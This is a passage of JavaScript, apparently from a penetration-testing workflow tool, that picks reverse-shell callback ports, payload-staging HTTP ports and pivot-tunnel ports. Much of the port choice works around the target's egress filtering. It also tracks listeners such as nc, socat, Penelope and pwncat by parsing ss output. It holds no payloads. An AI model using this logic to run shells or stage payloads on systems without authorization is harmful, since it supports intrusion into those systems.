    if (wantArsenal && (e.role === 'http-staging' || e.role === 'HTTP Server') && e.servesArsenal && e.status !== 'conflict') return false;
    return true;
  }

  function hasHostFoothold(factsInput, targetIp) {
    var list = supportedFacts(factsInput, targetIp);
    for (var i = 0; i < list.length; i++) {
      var k = list[i].kind || '';
      if (/^(?:foothold\.|access\.(?:shell|user|admin|system|root)$)/.test(k)) return true;
    }
    return false;
  }

  function resolveLport(eng, targetFacts, opts) {
    opts = opts || {};
    var p = ensure(eng);
    reclaimRootedListeners(eng, collectRootFlagTargets(eng, targetFacts));
    var entries = p.entries;
    var targetIp = String(opts.target || (eng && eng.activeTarget) || '').trim();
    var isPostFoothold = opts.postFoothold != null ? Boolean(opts.postFoothold) : hasHostFoothold(targetFacts, targetIp);
    var eg = extractEgressInfo(targetFacts, targetIp);
    var pool = CALLBACK_POOL.slice();

    var allowedFilter = function (pt) {
      if (eg.blockedPorts[pt]) return false;
      if (eg.allowedPorts) return eg.allowedPorts.indexOf(pt) >= 0;
      return true;
    };

    var filtered = pool.filter(allowedFilter);
    if (eg.allowedPorts && eg.allowedPorts.indexOf('80') >= 0 && !eg.blockedPorts['80']) {
      var non80Free = filtered.filter(function (pt) { return !isPortBusyForCallback(entries, pt, targetIp, isPostFoothold); });
      if (non80Free.length === 0 && !isPortBusyForCallback(entries, '80', targetIp, isPostFoothold)) {
        filtered.push('80');
      }
    }
    if (!filtered.length && !eg.allTcpBlocked && !eg.allowedPorts) filtered = pool.slice();

    var tl = targetIp && p.targetLports[targetIp] ? p.targetLports[targetIp] : null;
    if (tl && tl.pinned && tl.port && !isPortBusyForCallback(entries, tl.port, targetIp, isPostFoothold, true) && !eg.blockedPorts[tl.port]) {
      return { port: tl.port, rotatedFrom: '', reason: 'pinned', busyOwner: null, candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold) };
    }

    var paramPort = cleanPort(opts.paramLport || p.defaultLport || (eng && eng.params && eng.params.lport));
    if (targetIp && paramPort && entries[paramPort] && entries[paramPort].status === 'in_use') {
      var lsnKeys = Object.keys(entries);
      for (var li = 0; li < lsnKeys.length; li++) {
        var lk = lsnKeys[li], le = entries[lk];
        if (le && lk !== paramPort && le.status === 'listening' && !le.reclaimable && (le.role === 'shell-listener' || le.role === 'Shell Listener') && le.target === targetIp && allowedFilter(lk)) {
          return { port: lk, rotatedFrom: '', reason: 'sticky-listener', busyOwner: null, candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold) };
        }
      }
    }
    if (paramPort && (paramPort !== '4444' || p.defaultLport === '4444') && !isPortBusyForCallback(entries, paramPort, targetIp, isPostFoothold, false) && allowedFilter(paramPort)) {
      return { port: paramPort, rotatedFrom: '', reason: 'params', busyOwner: null, candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold) };
    }

    if (targetIp) {
      var eKeys = Object.keys(entries);
      for (var s = 0; s < eKeys.length; s++) {
        var ek = eKeys[s], ee = entries[ek];
        if (!ee || !allowedFilter(ek)) continue;
        if (!isPostFoothold && ee.status === 'listening' && ee.target === targetIp && (ee.role === 'shell-listener' || ee.role === 'Shell Listener')) {
          return { port: ek, rotatedFrom: '', reason: 'sticky-listener', busyOwner: null, candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold) };
        }
        if (isReusablePenelopeEntry(ee, targetIp, false)) {
          return { port: ek, rotatedFrom: '', reason: 'reusable-penelope', busyOwner: null, candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold) };
        }
      }
    }

    var rotatedFrom = '';
    var busyOwner = null;
    var reason = eg.allowedPorts ? 'egress-allowed' : 'pool-default';
    for (var i = 0; i < filtered.length; i++) {
      var cand = filtered[i];
      if (!isPortBusyForCallback(entries, cand, targetIp, isPostFoothold)) {
        return {
          port: cand,
          rotatedFrom: rotatedFrom,
          reason: rotatedFrom ? ('rotated-' + reason) : reason,
          busyOwner: busyOwner,
          candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold)
        };
      }
      if (!rotatedFrom) {
        rotatedFrom = cand;
        busyOwner = entries[cand] || null;
      }
    }

    for (var dyn = 4450; dyn <= 4499; dyn++) {
      var dp = String(dyn);
      if (allowedFilter(dp) && !isPortBusyForCallback(entries, dp, targetIp, isPostFoothold)) {
        return {
          port: dp,
          rotatedFrom: rotatedFrom || '443',
          reason: 'rotated-overflow',
          busyOwner: busyOwner,
          candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold)
        };
      }
    }

    var fallback = filtered[0] || '443';
    return {
      port: fallback,
      rotatedFrom: rotatedFrom,
      reason: eg.allTcpBlocked ? 'egress-blocked' : 'all-busy',
      busyOwner: busyOwner,
      exhausted: true,
      candidates: buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold)
    };
  }

  function buildCallbackCandidates(eng, targetFacts, entries, eg, targetIp, isPostFoothold) {
    var base = ['443', '8443', '8080', '53', '4445', '4444'];
    if (eg.allowedPorts && eg.allowedPorts.indexOf('80') >= 0) base.push('80');
    return base.map(function (pt) {
      var busy = isPortBusyForCallback(entries, pt, targetIp, isPostFoothold);
      var blocked = Boolean(eg.blockedPorts[pt] || (eg.allowedPorts && eg.allowedPorts.indexOf(pt) < 0));
      var ent = entries[pt] || null;
      var ownerLabel = ent ? (ent.label || ent.owner || ent.role || '') : '';
      var desc = describePortOwner(eng, targetFacts, pt, { currentTarget: targetIp, forRole: 'callback' });
      var busyLabel = desc.shortHost ? (desc.shortHost + ' · ' + desc.tool) : (ownerLabel || desc.tool || '');
      return {
        port: pt,
        busy: busy,
        blocked: blocked,
        protected: Boolean(ent && ent.protected),
        lingering: desc.lingering,
        reusablePenelope: Boolean(desc.reusablePenelope),
        sameTargetPenelope: Boolean(desc.sameTargetPenelope),
        penelopeSaturated: Boolean(desc.penelopeSaturated),
        penelopeNearCap: Boolean(desc.penelopeNearCap),
        sessionCount: desc.sessionCount || 0,
        maxSessions: desc.maxSessions || 0,
        pillTag: desc.pillTag,
        tooltip: desc.tooltip,
        callout: desc.callout,
        targetIp: desc.targetIp,
        shortHost: desc.shortHost,
        fullHost: desc.fullHost,
        tool: desc.tool,
        busyLabel: busyLabel,
        ownerLabel: ownerLabel
      };
    });
  }

  function resolveStagingPort(eng, targetFacts, opts) {
    opts = opts || {};
    var p = ensure(eng);
    reclaimRootedListeners(eng, collectRootFlagTargets(eng, targetFacts));
    var entries = p.entries;
    var targetIp = String(opts.target || (eng && eng.activeTarget) || '').trim();
    var wantArsenal = opts.servesArsenal !== false;
    var now = Number(opts.now || Date.now());
    var eg = extractEgressInfo(targetFacts, targetIp);

    var allowedFilter = function (pt) {
      if (eg.blockedPorts[pt]) return false;
      if (eg.allowedPorts) return eg.allowedPorts.indexOf(pt) >= 0;
      return true;
    };

    var preferredStagePort = cleanPort(p.pinnedStagingPort || (eng && eng.params && (eng.params.lhttp_port || eng.params.http_port)));
    if (preferredStagePort && (wantArsenal || preferredStagePort !== '80') && !isPortBusyForStaging(entries, preferredStagePort, wantArsenal) && allowedFilter(preferredStagePort)) {
      var pe = entries[preferredStagePort];
      var pVerified = pe && pe.servesArsenal ? Number(pe.lastVerifiedAt || pe.startedAt || 0) : 0;
      return {
        port: preferredStagePort,
        reusingActive: Boolean(pe && pe.servesArsenal && pe.status !== 'free' && pe.status !== 'conflict'),
        freshVerified: Boolean(pVerified && (now - pVerified) <= FRESH_ARSENAL_MS),
        lastVerifiedAt: pVerified,
        needsSudo: parseInt(preferredStagePort, 10) < 1024,
        rotatedFrom: '',
        candidates: buildStagingCandidates(eng, targetFacts, entries, eg, wantArsenal, targetIp)
      };
    }

    if (wantArsenal) {
      var eKeys = Object.keys(entries);
      for (var i = 0; i < eKeys.length; i++) {
        var k = eKeys[i], e = entries[k];
        if (e && (e.role === 'http-staging' || e.role === 'HTTP Server') && e.servesArsenal && e.status !== 'free' && e.status !== 'closed' && e.status !== 'conflict' && allowedFilter(k)) {
          var vAt = Number(e.lastVerifiedAt || e.startedAt || 0);
          return {
            port: k,
            reusingActive: true,
            freshVerified: Boolean(vAt && (now - vAt) <= FRESH_ARSENAL_MS),
            lastVerifiedAt: vAt,
            needsSudo: parseInt(k, 10) < 1024,
            rotatedFrom: '',
            candidates: buildStagingCandidates(eng, targetFacts, entries, eg, wantArsenal, targetIp)
          };
        }
      }
    }

    var pool = wantArsenal ? STAGING_POOL.slice() : ['8000', '8081', '8888', '8880', '9090'];
    var rotatedFrom = '';
    for (var s = 0; s < pool.length; s++) {
      var cand = pool[s];
      if (!allowedFilter(cand)) {
        if (!rotatedFrom) rotatedFrom = cand;
        continue;
      }
      if (!isPortBusyForStaging(entries, cand, wantArsenal)) {
        return {
          port: cand,
          reusingActive: false,
          freshVerified: false,
          lastVerifiedAt: 0,
          needsSudo: parseInt(cand, 10) < 1024,
          rotatedFrom: rotatedFrom,
          candidates: buildStagingCandidates(eng, targetFacts, entries, eg, wantArsenal, targetIp)
        };
      }
      if (!rotatedFrom) rotatedFrom = cand;
    }

    var fb = wantArsenal ? '8000' : '8081';
    return {
      port: fb,
      reusingActive: false,
      freshVerified: false,
      lastVerifiedAt: 0,
      needsSudo: parseInt(fb, 10) < 1024,
      rotatedFrom: rotatedFrom,
      exhausted: true,
      candidates: buildStagingCandidates(eng, targetFacts, entries, eg, wantArsenal, targetIp)
    };
  }

  function buildStagingCandidates(eng, targetFacts, entries, eg, wantArsenal, targetIp) {
    return ['80', '8000', '8081', '8888'].map(function (pt) {
      var busy = isPortBusyForStaging(entries, pt, wantArsenal);
      var blocked = Boolean(eg.blockedPorts[pt] || (eg.allowedPorts && eg.allowedPorts.indexOf(pt) < 0));
      var ent = entries[pt] || null;
      var ownerLabel = ent ? (ent.label || ent.owner || ent.role || '') : '';
      var desc = describePortOwner(eng, targetFacts, pt, { currentTarget: targetIp, servesArsenal: wantArsenal, forRole: 'staging' });
      var busyLabel = desc.shortHost ? (desc.shortHost + ' · ' + desc.tool) : (ownerLabel || desc.tool || '');
      return {
        port: pt,
        busy: busy,
        blocked: blocked,
        reusing: Boolean(wantArsenal && ent && ent.servesArsenal && ent.status !== 'free' && ent.status !== 'conflict'),
        lingering: desc.lingering,
        pillTag: desc.pillTag,
        tooltip: desc.tooltip,
        callout: desc.callout,
        targetIp: desc.targetIp,
        shortHost: desc.shortHost,
        fullHost: desc.fullHost,
        tool: desc.tool,
        busyLabel: busyLabel,
        ownerLabel: ownerLabel
      };
    });
  }

  function resolveTunnelPort(eng, kind, targetFacts, targetIp) {
    var p = ensure(eng);
    var entries = p.entries;
    var eg = extractEgressInfo(targetFacts, targetIp);
    var pool = kind === 'socks' ? ['1080', '1081', '9055', '10808']
      : (kind === 'chisel' ? ['8080', '8443', '8000', '9001', '443']
      : ['11601', '11602', '443', '8443']);
    for (var i = 0; i < pool.length; i++) {
      var pt = pool[i];
      var ent = entries[pt];
      if (ent && (ent.role === 'pivot-tunnel' || ent.role === 'Pivot Relay') && ent.subRole === kind && ent.status !== 'conflict' && ent.status !== 'free' && (!targetIp || !ent.target || ent.target === targetIp)) {
        return pt;
      }
    }
    for (var j = 0; j < pool.length; j++) {
      var cand = pool[j];
      if (kind !== 'socks' && eg.allowedPorts && eg.allowedPorts.indexOf(cand) < 0) continue;
      if (kind !== 'socks' && eg.blockedPorts[cand]) continue;
      var ce = entries[cand];
      if (!ce || (!ce.protected && (ce.status === 'free' || ce.status === 'closed'))) return cand;
    }
    return pool[0];
  }

  function shouldPreferInBand(eng, targetFacts, targetIp) {
    var p = ensure(eng);
    var ip = String(targetIp || (eng && eng.activeTarget) || '').trim();
    if (p.preferInBandGlobal) return true;
    if (ip && p.preferInBandByTarget[ip]) return true;
    var eg = extractEgressInfo(targetFacts, ip);
    if (eg.allTcpBlocked) return true;
    if (eg.hasEgressBlocker && (!eg.allowedPorts || eg.allowedPorts.length === 0)) return true;
    if (eg.allowedPorts && eg.allowedPorts.length > 0) {
      var anyFree = eg.allowedPorts.some(function (pt) {
        var e = p.entries[pt];
        if (!e || e.status === 'free' || e.status === 'closed') return true;
        if ((e.role === 'http-staging' || e.role === 'HTTP Server') && e.servesArsenal && e.status !== 'conflict') return true;
        return false;
      });
      if (!anyFree) return true;
    }
    return false;
  }

  function reservePort(eng, port, meta) {
    var p = ensure(eng);
    var pt = cleanPort(port);
    if (!pt) return null;
    meta = meta || {};
    var now = Number(meta.now || Date.now());
    var role = meta.role || 'manual';
    var isProt = meta.protected != null ? Boolean(meta.protected)
      : (role === 'shell-listener' && meta.status === 'in_use') || role === 'pivot-tunnel' || role === 'Pivot Relay';
    var cur = p.entries[pt] || {};
    var sameRole = !cur.role || cur.role === role;
    if (p.clearedPorts && p.clearedPorts[pt]) delete p.clearedPorts[pt];
    if (p.manualReleaseAt && p.manualReleaseAt[pt]) delete p.manualReleaseAt[pt];
    if (p.closedPorts && p.closedPorts[pt]) delete p.closedPorts[pt];
    var nextTool = meta.tool || (sameRole ? cur.tool : '') || '';
    var nextTarget = meta.target != null ? String(meta.target) : (sameRole ? (cur.target || '') : '');
    var mergedTargets = [];
    if (sameRole && nextTool === 'Penelope' && !meta.reclaimable) {
      var prevArr = Array.isArray(cur.targets) ? cur.targets : (cur.target ? [cur.target] : []);
      for (var ti = 0; ti < prevArr.length; ti++) {
        if (prevArr[ti] && mergedTargets.indexOf(prevArr[ti]) < 0) mergedTargets.push(prevArr[ti]);
      }
      if (nextTarget && mergedTargets.indexOf(nextTarget) < 0) mergedTargets.push(nextTarget);
    } else if (nextTarget && nextTool === 'Penelope' && !meta.reclaimable) {
      mergedTargets.push(nextTarget);
    }
    var nextMaxSess = Number(meta.maxSessions || 0) || (sameRole && nextTool === 'Penelope' && !cur.reclaimable ? (Number(cur.maxSessions) || 5) : (nextTool === 'Penelope' ? 5 : 0));
    var nextSessCnt = meta.sessionCount != null ? Number(meta.sessionCount) : (sameRole && nextTool === 'Penelope' && !cur.reclaimable ? (Number(cur.sessionCount) || 0) : 0);
    p.entries[pt] = {
      port: pt,
      proto: meta.proto || (sameRole ? cur.proto : '') || 'tcp',
      status: meta.status || (sameRole ? cur.status : '') || 'reserved',
      role: role,
      subRole: meta.subRole || (sameRole ? cur.subRole : '') || '',
      tool: nextTool,
      owner: meta.owner || (sameRole ? cur.owner : '') || '',
      label: meta.label || (sameRole ? cur.label : '') || meta.owner || role,
      target: nextTarget,
      targets: mergedTargets.length ? mergedTargets : undefined,
      maxSessions: nextMaxSess || undefined,
      sessionCount: nextSessCnt || undefined,
      pid: meta.pid != null ? String(meta.pid) : (sameRole ? (cur.pid || '') : ''),
      dir: meta.dir || (sameRole ? cur.dir : '') || '',
      servesArsenal: meta.servesArsenal != null ? Boolean(meta.servesArsenal) : Boolean(sameRole && cur.servesArsenal),
      protected: isProt,
      reclaimable: Boolean(meta.reclaimable),
      startedAt: (sameRole && !cur.reclaimable && cur.startedAt) ? cur.startedAt : now,
      lastVerifiedAt: meta.lastVerifiedAt != null ? Number(meta.lastVerifiedAt) : ((sameRole && cur.lastVerifiedAt) || now)
    };
    return p.entries[pt];
  }

  function markFree(eng, port, opts) {
    var p = ensure(eng);
    var pt = cleanPort(port);
    if (!pt) return { ok: true, freed: false };
    var cur = p.entries[pt] || null;
    opts = opts || {};
    if (cur && cur.protected && !opts.confirmed) {
      return { ok: false, needsConfirm: true, entry: cur };
    }
    if (!cur && !opts.confirmed && !opts.force) {
      return { ok: true, freed: false };
    }
    var releaseTs = toTsMs(opts.now || Date.now());
    if (cur) delete p.entries[pt];
    p.clearedPorts[pt] = releaseTs;
    p.manualReleaseAt[pt] = releaseTs;
    p.closedPorts[pt] = {
      port: pt,
      status: 'closed',
      closedAt: releaseTs,
      manualReleaseAt: releaseTs,
      role: (cur && cur.role) || '',
      tool: (cur && cur.tool) || '',
      target: (cur && cur.target) || ''
    };
    if (p.pinnedStagingPort === pt) p.pinnedStagingPort = '';
    var tks = Object.keys(p.targetLports);
    for (var i = 0; i < tks.length; i++) {
      if (p.targetLports[tks[i]] && p.targetLports[tks[i]].port === pt) {
        delete p.targetLports[tks[i]];
      }
    }
    return { ok: true, freed: true, closedAt: releaseTs, manualReleaseAt: releaseTs };
  }

  function selectCardPort(eng, kind, port, targetIp) {
    var p = ensure(eng);
    var pt = cleanPort(port);
    if (!pt) return false;
    var explicitTargetIp = String(targetIp || '').trim();
    var ip = explicitTargetIp || String((eng && eng.activeTarget) || '').trim();
    if (kind === 'staging' || kind === 'http') {
      p.pinnedStagingPort = pt;
      if (explicitTargetIp && explicitTargetIp !== '*') {
        p.transferModeByTarget[explicitTargetIp] = 'http:' + pt;
        p.preferInBandByTarget[explicitTargetIp] = false;
      }
      return true;
    }
    if (ip) {
      p.targetLports[ip] = { port: pt, pinned: true, updatedAt: Date.now() };
    } else if (eng && eng.params) {
      eng.params.lport = pt;
    }
    return true;
  }

  function setPreferInBand(eng, enabled, targetIp) {
    var p = ensure(eng);
    var flag = Boolean(enabled);
    var ip = String(targetIp || '').trim();
    if (ip && ip !== '*') {
      p.preferInBandByTarget[ip] = flag;
      if (flag) {
        p.transferModeByTarget[ip] = 'inband';
      } else if (p.transferModeByTarget[ip] === 'inband') {
        delete p.transferModeByTarget[ip];
      }
    } else {
      p.preferInBandGlobal = flag;
    }
    return flag;
  }

  function setTransferMode(eng, modeSpec, targetIp) {
    var p = ensure(eng);
    var ip = String(targetIp || (eng && eng.activeTarget) || '').trim();
    var raw = String(modeSpec == null ? '' : modeSpec).trim().toLowerCase();
    if (!raw || raw === 'auto') {
      if (ip && ip !== '*') {
        delete p.transferModeByTarget[ip];
        p.preferInBandByTarget[ip] = false;
      } else {
        p.preferInBandGlobal = false;
      }
      return '';
    }
    if (raw === 'winrm' || raw === 'winrm-upload') {
      if (ip && ip !== '*') {
        p.transferModeByTarget[ip] = 'winrm';
        p.preferInBandByTarget[ip] = false;
      } else {
        p.preferInBandGlobal = false;
      }
      return 'winrm';
    }
    if (raw === 'inband') {
      if (ip && ip !== '*') {
        p.transferModeByTarget[ip] = 'inband';
        p.preferInBandByTarget[ip] = true;
      } else {
        p.preferInBandGlobal = true;
      }
      return 'inband';
    }
    var hm = /^(?:http:)?(\d+)$/.exec(raw);
    if (hm) {
      var pt = cleanPort(hm[1]);
      if (pt) {
        p.pinnedStagingPort = pt;
        if (ip && ip !== '*') {
          p.transferModeByTarget[ip] = 'http:' + pt;
          p.preferInBandByTarget[ip] = false;
        } else {
          p.preferInBandGlobal = false;
        }
        return 'http:' + pt;
      }
    }
    return '';
  }

  function resolveTransferMode(eng, targetFacts, targetIp, opts) {
    opts = opts || {};
    var p = ensure(eng);
    var ip = String(targetIp || (eng && eng.activeTarget) || '').trim();
    var canWinrm = Boolean(opts.hasEvilWinrm && !opts.hasWinrmUploadFail && opts.isWin !== false);
    if (opts.forceInBand === true) {
      return { mode: 'inband', port: '', explicit: true, canWinrm: canWinrm };
    }
    var pref = (ip && p.transferModeByTarget && p.transferModeByTarget[ip]) ? String(p.transferModeByTarget[ip]) : '';
    if (opts.forceInBand === false && pref === 'inband') pref = '';
    if (pref === 'inband') {
      return { mode: 'inband', port: '', explicit: true, canWinrm: canWinrm };
    }
    var hm = /^http:(\d+)$/.exec(pref);
    if (hm) {
      return { mode: 'http', port: cleanPort(hm[1]) || '80', explicit: true, canWinrm: canWinrm };
    }
    if (pref === 'winrm' && canWinrm) {
      return { mode: 'winrm-upload', port: '', explicit: true, canWinrm: canWinrm };
    }
    var explicitInBand = Boolean(p.preferInBandGlobal || (ip && p.preferInBandByTarget[ip]));
    if (explicitInBand && opts.forceInBand !== false) {
      return { mode: 'inband', port: '', explicit: true, canWinrm: canWinrm };
    }
    if (canWinrm) {
      return { mode: 'winrm-upload', port: '', explicit: false, canWinrm: canWinrm };
    }
    var autoInBand = opts.forceInBand != null ? Boolean(opts.forceInBand) : shouldPreferInBand(eng, targetFacts, ip);
    if (autoInBand) {
      return { mode: 'inband', port: '', explicit: false, canWinrm: canWinrm };
    }
    return { mode: 'http', port: '', explicit: false, canWinrm: canWinrm };
  }

  function mapSsProcToTool(procName, role, existing) {
    var pn = String(procName || '');
    if (/penelope/i.test(pn)) return 'Penelope';
    if (/pwncat/i.test(pn)) return 'pwncat';
    if (/socat/i.test(pn)) return 'socat';
    if (/(?:^|\/)(?:nc|ncat|netcat|rlwrap)\b/i.test(pn)) return 'nc';
    if (/ligolo/i.test(pn)) return 'Ligolo';
    if (/chisel/i.test(pn)) return 'Chisel';
    if (/python/i.test(pn)) {
      if (role === 'shell-listener' || role === 'Shell Listener') {
        return (existing && existing.tool) || 'Shell Listener';
      }
      return 'HTTP Server';
    }
    return (existing && existing.tool) || pn || '';
  }

  function syncFromSsSnapshot(eng, textOrSockets, opts) {
    var p = ensure(eng);
    opts = opts || {};
    var now = Date.now();
    var evAt = opts.at != null ? toTsMs(opts.at) : 0;
    var seen = {};
    var count = 0;
    var lines = Array.isArray(textOrSockets) ? textOrSockets : String(textOrSockets || '').split(/\r?\n/);
    var sawTableHeader = lines.some(function (l) {
      return /^(?:Netid\s+State|Proto\s+Recv-Q)/i.test(String(l || '').trim());
    });
    var rootTargets = collectRootFlagTargets(eng, null);
    reclaimRootedListeners(eng, rootTargets);
    for (var i = 0; i < lines.length; i++) {
      var ln = String(lines[i] || '').trim();
      if (!ln || /^Netid\b|^State\b|^Active\b|^Proto\b|^===/i.test(ln)) continue;
      var m = /^(?:(tcp6?|udp6?)\s+)?(LISTEN|UNCONN|ESTAB)\s+\d+\s+\d+\s+(\S+):(\d+)\s+(\S+)/i.exec(ln)
        || /^(tcp6?|udp6?)\s+\d+\s+\d+\s+(\S+):(\d+)\s+(\S+)\s+(LISTEN|ESTABLISHED)/i.exec(ln);
      if (!m) continue;
      var proto = (m[1] || 'tcp').toLowerCase().indexOf('udp') === 0 ? 'udp' : 'tcp';
      var stateStr = (m[2] && /^(?:LISTEN|UNCONN|ESTAB)/i.test(m[2])) ? m[2].toUpperCase() : String(m[5] || 'LISTEN').toUpperCase();
      var localAddr = (m[2] && /^(?:LISTEN|UNCONN|ESTAB)/i.test(m[2])) ? m[3] : m[2];
      var portNum = (m[2] && /^(?:LISTEN|UNCONN|ESTAB)/i.test(m[2])) ? cleanPort(m[4]) : cleanPort(m[3]);
      if (!portNum) continue;
      if (/^127\.0\.0\.53|^::1$/.test(localAddr) && portNum === '53') continue;
      var relTs = releaseTimestamp(p, portNum);
      if (evAt > 0 && relTs > 0 && evAt <= relTs) continue;
      var procMatch = /users:\(\("([^"]+)",pid=(\d+)/i.exec(ln) || /\b(\d+)\/([A-Za-z0-9_.-]+)/.exec(ln);
      var procName = procMatch ? (procMatch[1] && isNaN(Number(procMatch[1])) ? procMatch[1] : procMatch[2]) : '';
      var pid = procMatch ? (!isNaN(Number(procMatch[1])) ? procMatch[1] : procMatch[2]) : '';
      seen[portNum] = true;
      count++;
      var existing = p.entries[portNum];
      if (existing && existing.protected) {
        existing.lastVerifiedAt = evAt > 0 ? Math.max(evAt, Number(existing.lastVerifiedAt || 0)) : now;
        if (pid && !existing.pid) existing.pid = pid;
        if (!existing.tool && procName) existing.tool = mapSsProcToTool(procName, existing.role, existing);
        continue;
      }
      var role = existing ? existing.role : 'daemon';
      var servesArsenal = existing ? Boolean(existing.servesArsenal) : false;
      var isProt = false;
      if (/ligolo|chisel/i.test(procName)) {
        role = 'pivot-tunnel';
        isProt = true;
      } else if (/python/i.test(procName) && (portNum === '80' || portNum === '8000' || portNum === '8081' || portNum === '8888')) {
        role = existing && existing.role ? existing.role : 'http-staging';
        if (existing && existing.servesArsenal) servesArsenal = true;
      } else if (/^(?:nc|ncat|rlwrap|socat|penelope|pwncat)$/i.test(procName)) {
        role = 'shell-listener';
        var existingRooted = Boolean(existing && (existing.reclaimable || (existing.target && rootTargets[existing.target])));
        if (stateStr.indexOf('ESTAB') === 0 && !existingRooted) isProt = true;
      }
      var keepReclaimable = Boolean((role === 'shell-listener' || role === 'Shell Listener') && existing && (existing.reclaimable || (existing.target && rootTargets[existing.target])));
      var mappedTool = mapSsProcToTool(procName, role, existing);
      reservePort(eng, portNum, {
        proto: proto,
        status: stateStr.indexOf('ESTAB') === 0 ? 'in_use' : (role === 'http-staging' ? 'in_use' : 'listening'),
        role: role,
        tool: mappedTool,
        owner: procName || (existing && existing.owner) || 'local-listener',
        label: (existing && existing.label) || (procName ? (procName + (pid ? ' (pid ' + pid + ')' : '')) : 'Local Listener'),
        pid: pid,
        servesArsenal: servesArsenal,
        protected: isProt && !keepReclaimable,
        reclaimable: keepReclaimable,
        now: evAt > 0 ? evAt : now,
        lastVerifiedAt: evAt > 0 ? evAt : now
      });
    }
    var curKeys = Object.keys(p.entries);
    for (var k = 0; k < curKeys.length; k++) {
      var ck = curKeys[k], ce = p.entries[ck];
      if (!seen[ck] && ce && !ce.protected && (count > 0 || sawTableHeader) && (!evAt || evAt >= toTsMs(ce.lastVerifiedAt || ce.startedAt || 0)) && (ce.role === 'daemon' || ce.role === 'http-staging' || ce.status === 'listening' || ce.reclaimable || ((ce.role === 'shell-listener' || ce.role === 'Shell Listener') && ce.status === 'in_use'))) {
        delete p.entries[ck];
        p.clearedPorts[ck] = evAt > 0 ? evAt : now;
      }
    }
    p.lastSsSyncAt = evAt > 0 ? Math.max(evAt, Number(p.lastSsSyncAt || 0)) : now;
    return { synced: count, at: evAt > 0 ? evAt : now };
  }

  function _extractServeDir(cmd) {
    var dirM = /--directory\s+['"]?([^\s;|&"']+)|(?:-d\s+['"]?([^\s;|&"']+))|\bcd\s+['"]?([^\s;|&"']+)\s*&&[^\r\n]*(?:http\.server|SimpleHTTPServer|updog|php\s+-S)/i.exec(String(cmd || ''));
    return dirM ? (dirM[1] || dirM[2] || dirM[3] || '') : '';
  }

  function _reserveHttpStaging(eng, hp, serveDir, targetIp, now) {
    var port = cleanPort(hp);
    if (!eng || !port) return null;
    var nowTs = Number(now || Date.now());
    var wwwDir = (eng.arsenal && eng.arsenal.wwwdir) || '.obol/arsenal/www';
    var dirStr = String(serveDir || '');
    var isArsenal = !dirStr || dirStr.indexOf('arsenal/www') >= 0 || dirStr.indexOf('arsenal_www') >= 0 || (wwwDir && dirStr.indexOf(wwwDir) >= 0) || (port === '80' && dirStr.indexOf('/tmp') < 0);
    return reservePort(eng, port, {
      status: 'in_use',
      role: 'http-staging',
      tool: 'HTTP Server',
      owner: 'python3 http.server',
      label: isArsenal ? 'Arsenal HTTP Server' : ('HTTP Server (' + (dirStr || 'custom') + ')'),
      target: targetIp || '',
      dir: dirStr,
      servesArsenal: isArsenal,
      protected: false,
      reclaimable: false,
      now: nowTs,
      lastVerifiedAt: nowTs
    });
  }

  function registerCommandHttpServer(eng, filledOrRawCmd, opts) {
    if (!eng || !filledOrRawCmd) return null;
    opts = opts || {};
    var cmd = String(filledOrRawCmd || '');
    var srvRe = /(?:python3?|py)\s+(?:-[A-Za-z]+\s+)*-m\s+(?:http\.server|SimpleHTTPServer)(?:\s+(?:--directory|-d)\s+[^\s;|&"']+)?(?:\s+(\d{1,5}))?\b|\bphp\s+-S\s+[^:\s]+:(\d{1,5})\b|\bupdog\b(?:[^\r\n]*?(?:-p|--port)\s+(\d{1,5}))?/i;
    var tokRe = /\b(?:http\.server|SimpleHTTPServer)(?:\s+(?:--directory|-d)\s+[^\s;|&"']+)?\s+\{\{([^}]+)\}\}|\bphp\s+-S\s+[^:\s]+:\{\{([^}]+)\}\}|\bupdog\b[^\r\n]*?(?:-p|--port)\s+\{\{([^}]+)\}\}/i;
    var m = srvRe.exec(cmd);
    var tm = tokRe.exec(cmd);
    if (!m && !tm) return null;
    var isUpdog = Boolean((tm && tm[3]) || (m && /^updog\b/i.test(m[0])));
    var hp = '';
    if (tm) {
      var tokInner = String(tm[1] || tm[2] || tm[3] || '').trim();
      var defM = /\|(\d{1,5})$/.exec(tokInner);
      hp = cleanPort(opts.stagePort) || (defM ? cleanPort(defM[1]) : '') || (isUpdog ? '9090' : '8000');
    } else {
      var litPort = (m[1] || m[2] || m[3] || '');
      hp = litPort ? cleanPort(litPort) : (isUpdog ? '9090' : '8000');
    }
    if (!hp) return null;
    var serveDir = _extractServeDir(cmd);
    return _reserveHttpStaging(eng, hp, serveDir, opts.target || '', opts.now || Date.now());
  }

  function reconcileFromIngest(eng, parsedFacts, rawCmd, rawOut, targetIp, opts) {
    if (!eng) return;
    var p = ensure(eng);
    opts = opts || {};
    var now = Date.now();
    var optAtMs = opts.at != null ? toTsMs(opts.at) : 0;
    var stampNow = optAtMs > 0 ? optAtMs : now;
    var cmd = String(rawCmd || '');
    var out = String(rawOut || '');
    var blob = cmd + '\n' + out;
    var ip = String(targetIp || eng.activeTarget || '').trim();
    var factsArr = Array.isArray(parsedFacts) ? parsedFacts : (parsedFacts && parsedFacts.facts) || [];

    function canClaimPort(portVal, factObj) {
      var cleanP = cleanPort(portVal);
      if (!cleanP) return false;
      var relTs = releaseTimestamp(p, cleanP);
      if (!relTs) return true;
      if (opts.at != null) {
        return optAtMs > 0 ? (optAtMs > relTs) : false;
      }
      if (factObj && (factObj.created_at || factObj.at)) {
        var fTs = toTsMs(factObj.created_at || factObj.at);
        if (fTs > 0) return fTs > relTs;
      }
      for (var pfi = 0; pfi < factsArr.length; pfi++) {
        var pf = factsArr[pfi];
        if (!pf || !pf.value) continue;
        var pfPort = cleanPort(pf.value.port || pf.value.lport || pf.value.socks_port || (pf.kind === 'pivot.tunnel.active' ? (pf.value.type === 'ligolo' ? '11601' : (pf.value.type === 'chisel' ? '8080' : '')) : ''));
        if (pfPort === cleanP && (pf.created_at || pf.at)) {
          var pfTs = toTsMs(pf.created_at || pf.at);
